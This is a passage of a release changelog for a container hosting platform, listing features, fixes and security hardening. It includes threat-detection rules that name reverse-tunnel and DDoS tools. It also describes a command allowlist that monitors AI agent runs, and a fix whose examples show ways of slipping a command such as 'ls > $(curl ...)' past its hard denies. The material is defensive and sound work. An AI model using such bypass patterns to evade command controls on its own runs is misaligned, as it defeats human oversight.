  (an earlier version moves it back) and prints the release the box is on.
  Without `--skills-version` a box stays on the skills release it has. The same
  field is `skills_version` on `ApplyBoxSkillSets` and on the
  `apply_box_skill_sets` MCP tool; `code install` takes `--skills-base-url`
  and `--skills-version`, and the `coding-agent` and `slides-agent` recipes
  take `skills_base_url` and `skills_version`. The daemon reads where signed
  skills releases are published from `CONTAINARIUM_SDLC_SKILLS_BASE_URL`;
  without it nothing changes. See `docs/design/sdlc-skills-option-b.md`.
- **The air-gapped bundle can carry a pinned, verified skills release**
  (#3731). With `SDLC_SKILLS_BASE_URL` and `SDLC_SKILLS_VERSION` set,
  `scripts/bundle/download-deps.sh` fetches that signed skills release and
  caches it only if its signature and digest verify; `build-bundle.sh` verifies
  it again and ships it as `sdlc-skills/` with the installer beside it, so a
  box user on an air-gapped host installs it with no network. `latest` is
  refused: a bundle pins the version it carries. New
  `scripts/install-sdlc-skills.sh --fetch-only <dir>` does the fetch and
  verification. Without the two variables the bundle is unchanged. See
  `scripts/bundle/README.md`.

### Fixed

- **Re-deploying a cluster's autoscaler credential now restarts the autoscaler** (#3718). The deploy used to leave a running autoscaler on the credential it loaded at start, so a re-minted credential was written to disk but not presented. The bootstrap now restarts the unit when the credential, cloud-config or unit changed (or the unit is not running), and leaves an unchanged one alone. Autoscalers that were re-minted before this fix pick up the new credential on the next deploy or restart.
- **Clusters deployed before the autoscaler restart fix are re-deployed once** (#3720). A cluster that already carried the id-bearing autoscaler credential, but was last deployed before the bootstrap restarted the autoscaler on a credential change, is re-deployed once so the running autoscaler picks up its credential. A failed re-deploy is logged and retried; the cluster stays ready.

## [0.137.1] - 2026-11-14


### Fixed

- **The release build no longer breaks when `caddy-l4` ships a release that needs a newer Caddy** (#3714). `make build-caddy` pinned Caddy but let the `caddy-l4` plugin float to its newest version; `caddy-l4 v0.1.3` requires a newer Caddy than the pin, so the `v0.137.0` release build failed before publishing any binaries. The plugin is now pinned (`CADDY_L4_VERSION`), and a test fails if it is ever left unpinned. `v0.137.0` was tagged but never published; this ships in `v0.137.1`.

### Upgrading

- **`v0.137.0` was tagged but never published; install `v0.137.1`** (#3714). The `v0.137.0` release build failed before it published any binary, signature or chart (see the `caddy-l4` fix under Fixed), so the `0.137.0` entry above describes content that first shipped in `v0.137.1`. Nothing else differs between the two. A PyPI package and container images were published under `0.137.0` before the failure; use `0.137.1`.

## [0.137.0] - 2026-11-14


### Added

- **Apply a bootstrap bundle to an existing box from the daemon** (#3694).
  New `ApplyBoxBootstrap` RPC (`POST /v1/containers/{name}/bootstrap:apply`)
  runs the same preflight and bundle script `containarium code install
  --bootstrap-url` runs over SSH, inside the box as the box user (one apply
  per box at a time), and returns the applied bundle's `bundle_revision`. The URL is treated as a single-use credential
  and never appears in the daemon's logs or errors. Failures are typed
  (`BoxBootstrapFailure` in a `google.rpc.ErrorInfo`, with the script's exit
  code); daemons that support it advertise the `box_bootstrap` capability.
  From the shell: `containarium code bootstrap <box> --via-daemon --server
  <host> --url <url> [--box-user <user>]`.
- **Threat sentry flags outbound DDoS / proxy fan-out** (#3709). A new `OUTBOUND_FANOUT` rule raises a MEDIUM, record-only finding when one container reaches many distinct public addresses in a short window (the finding names the box): 15 or more on open-proxy ports (the shape of a DDoS or scraping tool rotating a public proxy list), or 200 or more on non-web ports below 32768 (a scanner). Web, DNS and NTP traffic, replies to clients, private and reserved destinations never count; IPv4 only. Previously no rule saw this traffic, so such a tool ran unnoticed unless a provider firewall happened to match its destination port.
- **Opt-in response to outbound fan-out** (#3709). Set `CONTAINARIUM_THREAT_FANOUT_RESPOND=1` to raise a box-attributed fan-out finding to HIGH so it becomes eligible for the existing process policy (throttle or freeze, with a TTL). Off by default; the policy's default action is still `ALERT`, so nothing is contained until an operator also chooses an action. A fan-out finding never kills a process.
- **Per-box outbound connection-rate cap** (#3709). The eBPF network policy can now cap how many new outbound TCP connections a box opens per second to public addresses, the way a DDoS or scraping tool behaves. It needs the BPF object built with `-mcpu=v3` and a 5.12+ kernel. Off by default. Set `CONTAINARIUM_EGRESS_CONN_CAP_PER_SEC` to turn it on; `CONTAINARIUM_EGRESS_CONN_CAP_MODE` is `log_only` (default: count and report) or `enforce` (drop, and only when the network-policy enforce switch is armed). Reported as a `conn-cap` deny event, one per box per second.
- **Flow log: attribute a provider egress alert to a box** (#3709). A cloud firewall alert names a VM and a destination but not the box. Set `CONTAINARIUM_THREAT_FLOWLOG_HOURS` (1 to 72) to keep an in-memory, size-bounded record of which box contacted which public address, and ask it with `containarium security flow-history <ip> [--port N] [--since 24h]` (or the `query_flow_history` MCP tool, or `GET /v1/security/flow-history`). Off by default because it retains destination addresses; a restart empties it; every answer states the time it covers so an empty result is not mistaken for "no box did it".
- **Abuse-tool rule: reverse tunnels and DDoS tools** (#3709). A new `ABUSE_TOOL` rule raises a MEDIUM, record-only finding when a box runs a reverse-tunnel client (`frpc`, `frps`, `chisel`, `rathole`) or a known DDoS / stress tool, by binary name or by the script an interpreter was asked to run. Unlike the miner-signature rule it is never acted on by the process responder and never kills a process, because a tunnel client has legitimate uses. Needs exec telemetry.

### Changed

- **`WriteBoxFile` can place a file for a run in the run user's home** (#3678).
  Platform runs on a box with a recorded tool-access level execute as the
  unprivileged run user (`ctn-run`), which could not read a file placed in the
  owner's home with mode 0600, so an attachment sent with a run was invisible
  to it. `WriteBoxFile` and `WriteBoxFileStream` take a new `for_run` field
  (`containarium code put-file --for-run`, the MCP `put_file` argument
  `for_run`): on such a box the file is placed in the run user's home, placed
  and owned by the run user, with the same path rules, modes, atomic rename and
  checksum check. The run user's home is `0700`, so no other non-root user on
  the box can read the file. The run user is created first if the box has not
  had a run yet, `path` is relative to the run user's home, and the response's
  `path` is where the file is. An unreadable level or a run user that cannot be
  created is `UNAVAILABLE` and writes nothing. A path the run staging step
  rewrites at each run start is `INVALID_ARGUMENT` there (#3701). Without
  `for_run`, or on a box with no recorded level, nothing changes: the file goes
  into the owner's home, where an SSH run reads it. Advertised as the
  `box_files_run_user` capability. See `docs/BOX-RUN-API.md`.

### Fixed

- **A run-user file write beneath a platform-managed file is refused** (#3701). A file written for a run could sit beneath a managed name such as `.gitconfig`, which turns that name into a directory and makes the next run start fail. Any path beneath a managed file is now refused before anything is written.
- **First use of a run user no longer fails when two writes or runs race to create it** (#3702). The provisioning step checked for the run user and then created it; if another write or run created it in between, the create failed and the caller got an error. The create now accepts an existing user and still fails for a real error.

### Security

- **Root-run steps inside a box no longer follow a symlink planted in the box user's home** (#3670). The podman restart unit enable, the `slides` directory setup and the kubeflow manifests ownership change ran as root over paths the box user owns. A symlink on those paths could redirect the write or the chown. Each step now refuses a symlink on its path, and the recursive chowns use `-h`.
- **Database dumps staged in a tenant container get an unguessable name** (#3680). A backup, restore or verification wrote its dump to a predictable path under `/tmp` in the tenant container, as root, so a tenant who guessed the name could pre-place a symlink and have the dump written through it. Each staging path now carries a 16-byte random suffix.
- **The CLI and client read HTTP response bodies through a 16 MiB cap** (#3687). The typed client and the CLI commands read each response body whole with `io.ReadAll`, so a large or endless body from the daemon could grow the process without limit. They now read through the shared capped reader; a body over the cap is an error, not buffered in full.
- **The reverse proxy reads upstream response bodies through the 16 MiB cap** (#3687). The tenant-facing proxy (HTTP and L4) buffered each upstream response whole with `io.ReadAll`. It now reads through the shared capped reader; a body over the cap is an error.
- **Guacamole, model-gateway, runner and pentest HTTP bodies are read through the 16 MiB cap** (#3687). The remaining unbounded reads of upstream response bodies, and of inbound model-gateway request bodies, now go through the shared capped reader; a body over the cap is an error.
- **Tracker API responses are read through the 16 MiB cap** (#3687). The GitHub and GitLab tracker adapters read each response body whole with `io.ReadAll`. They now read through the shared capped reader; a body over the cap is an error.
- **Kubernetes boxes carry their isolation class and TTL** (#3688). The Box CRD now has an `isolation` field (`container`, the default, or `vm`), and the controller maps it and `ttlSeconds` in both directions. A box that asks for `vm` is refused with a `IsolationUnsupported` condition, because a pod has no VM to offer; before, the field was dropped and the box ran as a shared-kernel pod. `ttlSeconds` is enforced: an expired box is deleted and a live one is requeued for its expiry.
- **A cluster's machine certificate names its immutable id** (#3689, stage 2). New cluster certificates carry the cluster id in the subject, and the autoscaler endpoint refuses a certificate issued for an earlier cluster that had the same name. Certificates already issued by name only keep working until the cluster is re-minted.
- **Ready clusters are re-issued the id-bearing autoscaler credential** (#3689, stage 3a). A ready cluster still on the name-only credential is moved onto the id-bearing one, one at a time, on each reconcile pass. A failed re-issue is logged and retried; the cluster stays ready. The server logs how many ready clusters remain on the name-only credential. Name-only credentials are still accepted.
- **Traffic from a box is attributed to a tenant by its host-known address only** (#3690). The network-policy plan keyed the `ip_tenant` map on the address the guest reports about itself, so a box could claim another tenant's address and have that address attributed to its own tenant. Attribution now uses the host-known address (device config or a DHCP lease that agrees). A box with no host-known address gets no attribution row, which is a failure for that box only.
- **Staging into a run user's home no longer follows a planted symlink** (#3703). The run staging step runs as root and writes, deletes and changes ownership under the run user's home. A symlink the run user placed there could redirect those operations to a file of its choice. The step now refuses a symlink on each target path and changes ownership without following links.

## [0.136.0] - 2026-11-12


### Added

- **A refused audit anchor is visible outside the log** (#3549). When the
  daemon refuses to anchor the audit hash chain on every tick (the chain is
  behind the anchor file, for example after the audit database was recreated
  or restored, or a checkpoint is anchored with a different root),
  `/health` reports `degraded` with the reason `audit anchor refused`,
  `containarium doctor` lists `audit hash-chain anchoring` as degraded
  (readiness entry `containarium.audit_anchor`), and the metrics
  `containarium.audit.anchor.degraded` and `containarium.audit.anchor.refusals`
  report it. The daemon logs once what the state means, and every signal clears
  at the next successful publish. The operator security runbook has a new
  section, "The daemon refuses to anchor the audit chain".
- **`code run --workdir` and MCP `code_run` `workdir`** (#3613). `containarium
  code run <box> --workdir <dir>` starts a prompt or `--command` run in a
  directory under the box user's home instead of the home itself, and the
  platform MCP tool `code_run` takes the same `workdir` argument. The value
  follows `StartBoxRun`'s `workdir` rule (a clean relative path, nothing under
  `.ssh` or `.containarium`); the directory must already exist and is checked
  before anything on the box changes, never created and never replaced by the
  home. Session discovery and `--continue` follow the directory. With
  `--run-token-file` the value is sent as `StartBoxRunRequest.workdir`, only to a
  daemon that advertises `box_run_workdir`.

### Security

- **Jump-account `.ssh` handling no longer follows a symlink planted in the account's home** (#3650). The daemon, running as root, created and chowned `~/.ssh` by path, so a symlink the account put there could redirect the chown to an arbitrary target. Directory creation and ownership now walk the path with `openat(O_NOFOLLOW)` and `fchownat(AT_SYMLINK_NOFOLLOW)`: a symlink at `.ssh` or in its home is refused with an error, and the recursive chown never descends into a symlink.
- **Adding a jump account's SSH key no longer follows a symlink at `authorized_keys`** (#3651). The setup and update paths opened and chowned `authorized_keys` by path as root, so a symlink the account planted there could redirect the write and the ownership change. They now open the file relative to the `.ssh` directory with `O_NOFOLLOW` and change ownership on the open file; a symlink is refused with an error.
- **Host authorized_keys updates never follow a symlink at the file or its temp file** (#3652). `ReplaceAuthorizedKeys`, `AddAuthorizedKey` and `RemoveAuthorizedKey` read the file by path, wrote a temp file in the directory by path, and renamed it into place as root, and the count read did the same. A symlink planted at `authorized_keys` could make those reads and the ownership change touch an arbitrary file. They now read and write under the `.ssh` directory fd, with `O_NOFOLLOW` and `O_EXCL`, and set ownership on the open temp file. A symlink at `authorized_keys` is refused by the reads, and the replace path replaces the link itself rather than following it.
- **The agent-runtime installer no longer downloads to a fixed name in `/tmp`** (#3657). `install-agent-runtime.sh` runs as root and downloaded the bundle to `/tmp/agent-runtime-bundle.tar.gz`, so a symlink planted there could redirect the root download and extraction. The bundle now goes to a `mktemp` file, the same way the mcp-server download already does.
- **The Caddy home is handed to the caddy user with `chown -h`** (#3669). The host and the Caddy container re-own `/var/lib/caddy` with a recursive chown. It now runs with `-h`, so a symlink in that tree is never followed, and both sites share one argv so they cannot drift. GNU `chown -R` already does not traverse nested symlinks, so this is defence in depth rather than a fix for a reachable escape.
- **Secrets written inside a box are created private from their first byte** (#3671). The `lc-creds`, workspace token, MCP token, stack parameters, kubeconfig and VNC password files were written at the default umask and only chmod'ed afterwards, so another in-box user could read them briefly. Each write now runs under `umask 077`; the existing `chmod` stays.
- **The tunnel token is no longer in the systemd unit's command line** (#3672). `setup-peer.sh` and `install-lab-tunnel.sh` now write the token to `/etc/containarium/tunnel.token` (0600) and start the tunnel with `--token-file`, so the token does not appear in `ExecStart`, `systemctl cat`, or the process argv. Hosts set up before this change keep the old unit until the setup script is re-run.

## [0.135.1] - 2026-11-12


### Security

- **Peer jump-user setup refuses symlinks in the account's home** (#3653). `scripts/setup-peer-user.sh` runs as root and wrote `~/.ssh/authorized_keys` and re-owned `~/.ssh` by path, so a symlink in the home directory could redirect the write or chown. The script now refuses a symlink at the home directory, `.ssh` or `authorized_keys`, and re-owns the tree with `chown -h`.
- **The tunnel systemd unit that carries the tunnel token is written 0600** (#3654). `setup-peer.sh` and `install-lab-tunnel.sh` wrote `containarium-tunnel.service` with the token in `ExecStart` at the default umask (0644), readable by every local user. The unit is now written under `umask 077` and chmod 0600, which also tightens an existing file.
- **The ZFS encryption keyfile is never readable by other users, even briefly** (#3655). `setup-gpu-host.sh` created the keyfile with `dd` at the default umask and only tightened it to 0400 afterwards, leaving key material at 0644 for a window. A `create_keyfile` helper now creates it under `umask 077` and then sets 0400.
- **The workspace proxy's Caddyfile is created private** (#3656). The `agent-workspace` recipe wrote `/opt/wsauth/Caddyfile`, which holds the cookie token and the basic-auth hash, at the default umask. Every in-box user could read it. The step now sets `umask 077` before the write and `chmod 600` after it.

## [0.135.0] - 2026-11-12


### Added

- **A BYOC backend can be marked so it never serves a base domain it does not own** (#2262). New daemon flag `--byoc-backend`, set by `containarium pool join --byoc` (which refuses `--base-domain`; re-running without `--byoc` removes the mark). A marked daemon serves no base domain, passed or stored in `daemon_config`: no management apex route (the one saved before marking is deleted, and the route sync removes it from Caddy with its certificate subject), no `*.<base-domain>` wildcard certificate, nothing in `--public-base-domain` advertised. A stored or passed value is logged as a `WARNING: --byoc-backend` line, and is still used to name ingress routes so existing route IDs do not change. Current daemons write no bridge-DNS wildcard (#2732). Unmarked hosts behave as before. `docs/BYOC-BACKEND-BRINGUP.md` updated.
- **`--token-file` and `--stdin` for token-taking commands** (#3629). `containarium tunnel`, `hypervisor-agent`, and the admin `token` subcommands (`delegate`, `revoke`, `list-revoked`, `unscoped-report`) can now read the token from a file or standard input, keeping it out of process listings. The three sources are mutually exclusive, an unreadable or empty file/stdin is an error before any request, and passing `--token` alone still works but prints a deprecation warning to stderr.
- **Read a box's journal and container logs in one stream** (#3643). `containarium logs <box>` (and the MCP `box_logs` tool, over the new `TailBoxLogs` RPC at `GET /v1/containers/{username}/logs`) prints the box's systemd journal and the logs of the docker containers inside it, merged in time order and labelled `journal/<unit>` or `container/<name>`. `--since`, `--tail`, `--unit` and `--container` narrow the read, `--follow` keeps reading, and every read resumes from a cursor with no line repeated or skipped. Same access as `containarium code logs` (box owner or collaborator, `ssh:write`). A stopped box is reported, not started; boxes whose containers run on podman or rootless docker are reported as unsupported for now. See `docs/BOX-LOGS.md`.

### Fixed

- **A database backup with nothing to back up says why** (#3600, #3602). A
  backup that names no database and no hook used to fail with a generic
  `Internal` error when the container had no reachable Postgres or no
  database. It now fails with `FAILED_PRECONDITION` and a message that says
  what to do: fix the connection, name a database or a hook, or the container
  has no Postgres to back up. psql's output stays in the daemon log. A failure
  to run the listing at all, and any other failure, stays `Internal`.
- **A run start that gives up on its token install leaves no token behind**
  (#3622). When `StartBoxRun`'s per-run token install failed, timed out or was
  cancelled, the start failed but the token could stay in the box (an install
  that finished late still placed it), and a later run of the same name as the
  box owner then failed to start. The daemon now removes the token as root on
  every such path; after a timeout or cancel it does so once the install has
  finished, and it retries a removal that fails. Until the token is gone,
  another start of that run name is refused with `UNAVAILABLE`.

### Security

- **Helm chart: host-key checking is secure by default** (#3628). The chart no
  longer hardcodes `CONTAINARIUM_K8S_INSECURE_IGNORE_HOST_KEY=1`; the new value
  `daemon.insecureIgnoreHostKey` (default `false`) is the only way to set it.
  The gateway no longer silently falls back to ignoring host keys when a box
  has none to pin: it returns an error and the box start fails. To upgrade, run
  `helm upgrade` as usual; set `daemon.insecureIgnoreHostKey=true` only if you
  deliberately relied on ignoring host keys.
- **New owner, collaborator and Box tenant names must not contain `-container-` or end in `-container`** (#3630). One shared rule now guards collaborator creation, new box creation and Box CR `spec.tenant` (new CRs only), so a jump account built as `<owner>-container-<collaborator>` can no longer collide with another owner's box. Existing names are not renamed; `containarium audit names` lists them read-only.
- **Caddy no longer logs its environment or builds in a predictable temp path** (#3631). The generated Caddy systemd units (and `scripts/setup-caddy.sh`) drop `--environ`, which printed the DNS-provider credential to the journal at startup. The xcaddy source build now uses a private `0700` directory from `os.MkdirTemp` and removes it afterwards, instead of the shared `/tmp/caddy-build`. Existing hosts pick up the new unit text on the next Caddy reconcile.
- **Secret files are always written mode 0600, atomically** (#3632). The mTLS private keys, the pool-join auth and tunnel token files and the generated JWT secret were written with `os.WriteFile(..., 0600)`, which keeps the mode of a file that already exists, so a looser pre-existing file stayed readable. They now go through a shared `secretfile.Write` that writes a 0600 temp file in the same directory, fsyncs it and renames it into place.

## [0.134.0] - 2026-11-11


### Added

- **Recipe deploys can authorize SSH keys at create time** (#3514).
  `DeployRecipeRequest` gains `ssh_keys`, `containarium recipe deploy` gains a
  repeatable `--ssh-key <path>`, and the MCP `deploy_recipe` tool gains an
  optional `ssh_keys` array. The keys take the same path as
  `containarium create --ssh-key`: seeded into the box's `authorized_keys` and
  the key registry before the recipe's post_start runs, so the person a box
  was deployed for can reach it without a second `ssh-keys set` call. An
  invalid key, more than 32 keys, or a key over 8 KiB refuses the whole deploy
  with `InvalidArgument` before any box is created. Omitting the keys keeps
  the previous behaviour. A daemon older than this release ignores the field
  and creates the box without the keys.
- **`StartBoxRun` takes a `workdir`** (#3551). A prompt or command run can now
  start in a directory under the run's home (for example a project
  subdirectory) instead of the home itself. The value follows the same canonical
  relative-path rule as `WriteBoxFile`'s `path`; a directory that does not exist
  or is not a directory is refused with `FAILED_PRECONDITION` naming it before
  the run starts, and is never created. `BoxRun.workdir` reports it when listing
  runs. Advertised as the `box_run_workdir` capability.
- **`containarium code run --run-token-file <path>`** (#3610). Starts the run
  through the daemon API (`StartBoxRun`) instead of over SSH and sends the
  per-run token in the file as `run_token`. The file holds the token on one
  line; it is read, never printed or logged, and the token is never an
  argument. An unreadable or empty file is an error before any request. The
  token is sent only to a daemon that advertises the `box_run_token`
  capability; any other daemon is refused with a message naming it, and no run
  starts. The capability is read with the admin-only `GetSystemInfo`, so the
  flag needs an admin token; a non-admin box owner is refused
  (`PermissionDenied` from the capability check). No released daemon
  advertises it yet, so until one does the flag always ends in that refusal.
  `--approvals ask`, `--output-format-stream-json` and `--token-ttl` are
  refused with the flag. Without the flag `code run` is
  unchanged. The MCP tool `code_run` starts its run through the same function
  and takes no token parameter.

### Changed

- **Tenant guard reports degraded isolation on hosts without bridge NIC ACL support** (#3521). `GetNetworkGuardStatus` now sets `isolation_degraded` on the tenant guard whenever a create or a reconcile pass finds the host unable to carry NIC ACLs, and clears it once the host is supported. Creates still proceed (fail-open is unchanged); the signal is the status field plus the existing log line.

### Fixed

- **A failing operator-signature store no longer removes loaded signatures** (#3519).
  The enforcer keeps the last good signature set in the kernel when the store
  cannot be read, reports `OPERATOR_SIGNATURES_STALE` in the network-policy
  status, logs an alert, and recovers on its own when the store answers.

### Security

- **Box and skill names are quoted in in-box agent errors** (#3472). A box or
  skill name containing a newline or escape byte no longer reaches the logs
  raw through the error text of the in-box agent run and serve-mode paths; the
  names are quoted where the error is built. Other error paths are tracked as
  a follow-up.
- **Peer terminals use TLS when pool mTLS is on** (#3516). A terminal opened
  to a box on a peer backend was always proxied over `ws://`, so the user's
  bearer token and terminal I/O crossed the pool in plaintext even with peer
  mTLS enabled. An https peer is now dialled over `wss://`, verified against
  the pinned pool CA and presenting the daemon's leaf certificate. Pools
  without peer mTLS keep `ws://` as before.
- **Plaintext fallbacks now warn, and the peer fallback can be refused** (#3517). A new `--require-peer-mtls` daemon flag (env `CONTAINARIUM_REQUIRE_PEER_MTLS`) makes the plain-HTTP peer fallback a startup error. A scheme-less, non-loopback server endpoint in the CLI (stderr) and web UI (console) still falls back to `http://` but now warns; acknowledge with `CONTAINARIUM_ALLOW_PLAINTEXT_FALLBACK=1` (CLI) or the `containarium.allowPlaintextFallback` localStorage key (web UI). A non-loopback `http://` cloud control plane logs a warning. Defaults are unchanged; loopback never warns.
- **A network policy rule that fails to compile no longer empties the tenant's deny or egress list** (#3518). One non-IPv4 deny or egress CIDR used to drop the tenant's whole set silently, leaving denied destinations reachable. The daemon now keeps the tenant's last good egress and deny sets, logs the failure once per change, and `containarium network-policy status` reports the new `POLICY_COMPILE_FAILED` uncovered path for that tenant until the policy is fixed.
- **A failed tenant-label stamp no longer lets a cloud container start or be routed** (#3520). When the label on an existing cloud-assigned container is missing or stale and re-stamping fails, the container is not started and its routes are not applied; one that is already running is left running and reported `degraded`. The next reconcile cycle retries.
- **The daemon warns when its REST listener serves plain HTTP off the host** (#3522). The HTTP/REST listener binds all interfaces without TLS; at startup the daemon now logs a warning for a non-loopback bind unless an external TLS terminator is declared with the new `--rest-tls-terminator` daemon flag. Loopback binds never warn. Nothing else changes: the listener still serves plain HTTP, so put a reverse proxy or load balancer with TLS in front of it and set the flag. See `docs/REST-API-QUICKSTART.md`.
- **Opt-in TLS for the sentinel console router** (#3523). `--console-router-tls-cert` and `--console-router-tls-key` make the router accept TLS only and refuse plaintext clients; without them it stays plaintext and logs a startup warning. Plaintext is still the default in this release.
- **Go toolchain 1.26.11** (GO-2026-6859, `net/http`). `go.mod`, every CI workflow and the image builds moved from 1.26.10; the `govulncheck` gate was failing on the standard library advisory. No code change.

### Upgrading

- **Runs as the unprivileged run user now need a per-run token; the box
  principal is no longer staged for them** (#3581). This re-lands the change
  reverted in v0.132.0, now together with its senders and readers.
  - **What changes on the daemon.** `StartBoxRunRequest.run_token` is honoured:
    the daemon writes it to a 0600 file owned by the run's user
    (`/run/containarium/run-tokens/<run_name>.token`), exports
    `CONTAINARIUM_JWT_TOKEN_FILE` with that path for the run, and removes the
    file when the run exits or is stopped. The token is never in a command line
    or a script. The daemon advertises the `box_run_token` capability. It no
    longer copies the box principal into the run user's home
    (`~/.config/containarium/box-token`) and removes a copy an earlier daemon
    left there.
  - **Senders: upgrade every client that starts runs before, or together
    with, the daemon.** On a box with a recorded tool-access level, a
    `StartBoxRun` without `run_token` is now refused with
    `FAILED_PRECONDITION` naming `run_token` and `box_run_token`, before
    anything on the box is changed (prompt and command mode alike). An older
    client against a new daemon therefore cannot start runs on such a box; it
    is not silently left without a credential. A client must check
    `box_run_token` in `SystemInfo.capabilities` and then send the token. In
    this repo that is `containarium code run --run-token-file <path>` and the
    typed client's `StartBoxRun`. Runs on a box with no recorded level execute
    as the box owner and are unchanged, as are `containarium code run` without
    the flag and the MCP `code_run` tool (both use an SSH session).
  - **Readers: read `CONTAINARIUM_JWT_TOKEN_FILE`.** Anything a run starts that
    presented the staged principal (a credential helper, an MCP server, an MCP
    configuration that names `~/.config/containarium/box-token`) must take its
    credential from the file that variable names. `mcp-server` and the agent
    runtime in this repo already do. The daemon does not rewrite a staged MCP
    configuration.
  - **Order.** Upgrading clients first is safe: they send a token only to a
    daemon that advertises `box_run_token`. A daemon rolled back to a version
    without the capability ignores the field again, and stages the principal
    again on its next run.

## [0.133.1] - 2026-11-10


### Added

- **Per-run command event feed with sequence numbers** (#3582). Every event the run's audit sink writes now carries `seq` (`AgentCommandEvent.seq`): 1 for the first, +1 for each, assigned by the sink under its write lock (a client-sent value is overwritten) and continued, never reused, if the sink restarts for the same run. `GET /v1/containers/{username}/code-runs/{run_name}/command-events?afterSeq=N&limit=M` (`ListRunCommandEvents`, `ssh:write`, box owner or collaborator, read-only) returns `{"events":[{"seq":"1","event":{...}}],"ended":false}` in seq order after `afterSeq`; `limit` defaults to and is capped at 500. `ended` is true once the sink has finished (it creates a root-only `.done` marker after its last event) and the page reaches the last event, or for a run with no feed once it has stopped. `state` (`RUN_COMMAND_FEED_STATE_OPEN`, `_ENDED`, `_INCOMPLETE`) carries the same and one case more: `INCOMPLETE` when the run has stopped and its sink is gone without the marker (killed, or unable to start), so a reader stops polling a feed that can no longer end; `ended` stays false there. A sync error after an event line was written no longer lets the next event reuse its `seq`. A feed that holds another run's event or a gap is refused (`INTERNAL`), not returned.

- **Command allowlist and audit events for agent runs** (#3582). `StartBoxRunRequest.command_policy` (capability `box_run_command_policy`) installs a PreToolUse and PostToolUse hook pair (`agent-box permission-hook`) on a Claude Code run at a recorded tool-access level. Each shell command is classified before it runs: within the level it runs as before; outside it, it runs only when an org allowlist entry matches (an argv glob: exact executable, `*` within one argument, no shell operators); hard denies (network clients, `git push`, `git remote`, git transport options) and unmatched commands are refused with a typed close reason and a blocked event, and the run ends. Every command gets a start event before it runs and an end event with its exit code (never its output or environment), with arguments redacted from a default list plus `command_policy.redact_patterns`. Events go to a root-owned append-only file inside the box, written only by a root-run sink (`agent-box run-audit-sink`) the daemon starts before the run; the run user cannot write it. `StartBoxRunRequest.approval` carries the approval and approver ids of an approved re-run, which every event records; it is refused with `session_id` or `continue_session`, since an approval starts a new run. A command-mode run (`command`) with `command_policy` goes through the same decision and events: the root-owned agent-box decides the command before running it, and a refused command never runs (exit 120, a blocked event with its close reason). At `FULL_SUDO` all of this applies but is advisory, since the run user can become root; it is not a security boundary at that level. Network denial is command-level only (network client executables); `git clone`/`fetch` and package managers still reach the network. Every start event gets exactly one end event: when the run ends with a start still open, the sink writes the end itself, with outcome `NOT_RUN` and close reason `ENGINE_REFUSED` after a clean exit (the engine refused the command after the hook, so no post hook fired), or outcome `UNKNOWN` and close reason `INTERRUPTED` after any other exit (killed, timed out, crashed). The sink reads that exit status only from a root-only file written by `agent-box run-supervise`, the root parent the daemon launches the run through, so the run user cannot turn an interrupted run into a clean one by writing the run directory's exit file. A failed engine command's exit code is read only from an error text that begins with the line `Exit code N` (0-255); any other text records no exit code rather than a guess. Needs an agent-box with the new modes on the box.
- **MCP `create_backup` takes a whole box** (#3504). New argument `scope`:
  `"box"` backs up the tenant's whole box, like `containarium backup create
  --box`, and the backup restores with `restore_box_backup`. The tool and the
  CLI now call one shared client function. A box backup needs `key_mode`; the
  database-only arguments (`database`, `hook`, `hook_format`, `label`,
  `db_user`, `db_password`) and a `gcs` destination without `gcs_bucket` are
  refused before any request is sent. The call waits up to 30 minutes, as the
  CLI does over HTTP. Without `scope`, or with `"database"`, nothing changes.
- **Agent runs enforce an org command allowlist, with an audit event for every command (#3583).** A PreToolUse hook checks each shell command before it runs: hard denies first, then the org allowlist, then the level's own rules. A refused command is blocked and recorded with an audit event. A PostToolUse hook records the outcome of each command.
- **A run's command events are readable in order (#3597).** Each agent command event carries a sequence number, starting at 1. A new read-only `ListRunCommandEvents` RPC, with `GET /v1/containers/{username}/code-runs/{run_name}/command-events`, returns events after a sequence number. The run's feed is marked done when the run ends.

### Fixed

- **Command policy hard denies cannot be bypassed through a redirection or an assignment** (#3582). A command or process substitution after `>` or `<` (`ls > $(curl ...)`, `cat <(curl ...)`) is its own command and is checked; a `NAME=value` assignment's value is checked, and any `GIT_*` assignment is refused, in compound lines too. An allowlist entry that runs an interpreter on caller-chosen code (`sh -c *`, `python3 -c`, ...) is refused. Root copies `agent-box` only from a root-owned file that is not group- or world-writable. A refused policy setup restores a rotated-aside previous run.
- **`ApplyBoxSkillSets` refusal and help wording** (#3557). When the 30-second
  wait for a box ends with no run start recorded in flight, the
  `RUN_IN_PROGRESS` message now says "Retry shortly" instead of promising that
  a retry finds the box free: an apply can hold the box unrecorded for an
  instant. The `code skill-sets` help and the `apply_box_skill_sets` MCP tool
  description no longer say run starts held the box for 30 seconds; like
  `docs/BOX-RUN-API.md`, they say the message names the starts in flight at the
  moment the wait ended.

## [0.132.1] - 2026-11-09


### Fixed

- **The sidecar images pin `golang.org/x/net` v0.62.0** (#3577). The `otel-sidecar`, `sshpiper` and `slides-agent` (Caddy) images were published in v0.132.0 and then failed their release vulnerability scan on CVE-2026-78661, a denial of service in `golang.org/x/net/html` fixed in v0.62.0. v0.132.0's sidecar images did not pass that scan; use v0.132.1.

## [0.132.0] - 2026-11-08


### Added

- **Label-driven tracker dispatch is now opt-in per connection** (#3569, first
  slice). New policy field `dispatch_on_label` (`containarium tracker connect
  --dispatch-on-label`). Connections created from this release default to
  **off**: a tick no longer starts runs from `scope:<role>` labels or from
  removing `agent:needs-approval` / `agent:done` / `agent:failed` (the sweep and
  state-label retries still run). Existing connections are unchanged (on) until
  they opt out. The per-issue dispatch RPC that replaces the label path follows
  in a later release, ahead of any removal of the label path.
- **Managed toolchain release accepts a deployer-supplied extra lock** (#3570). Set
  `CONTAINARIUM_EXTRA_TOOLS_LOCK` (or `build.py --extra-lock`) to add pinned,
  digest-verified archive tools to the release; they resolve through
  `current/bin`, are inventoried in `manifest.json` with their lock digest, and
  are covered by the SBOM and scan check. New `containarium toolchain list`
  shows each tool's version and source. See `docs/MANAGED-TOOLCHAINS.md`.

### Changed

- **The managed-toolchain vulnerability gate accepts reviewed, expiring exceptions** (#3576). A finding with a fix still blocks publication unless `scripts/toolchains/trivy-exceptions.yaml` carries a path-scoped entry with a statement and an expiry date; when the date passes the scan fails again. One entry is in force for this release: CVE-2026-78661 (a `golang.org/x/net/html` denial of service) in the pinned `buf` 1.75.0, whose fix is not in a buf release yet, until 2026-12-09.

## [0.131.0] - 2026-11-05


### Added

- **`put_file`: an MCP tool that writes a file into a box** (#3548). The
  platform MCP server's `put_file` is a thin wrapper over the same client
  function as `containarium code put-file`, over `PUT
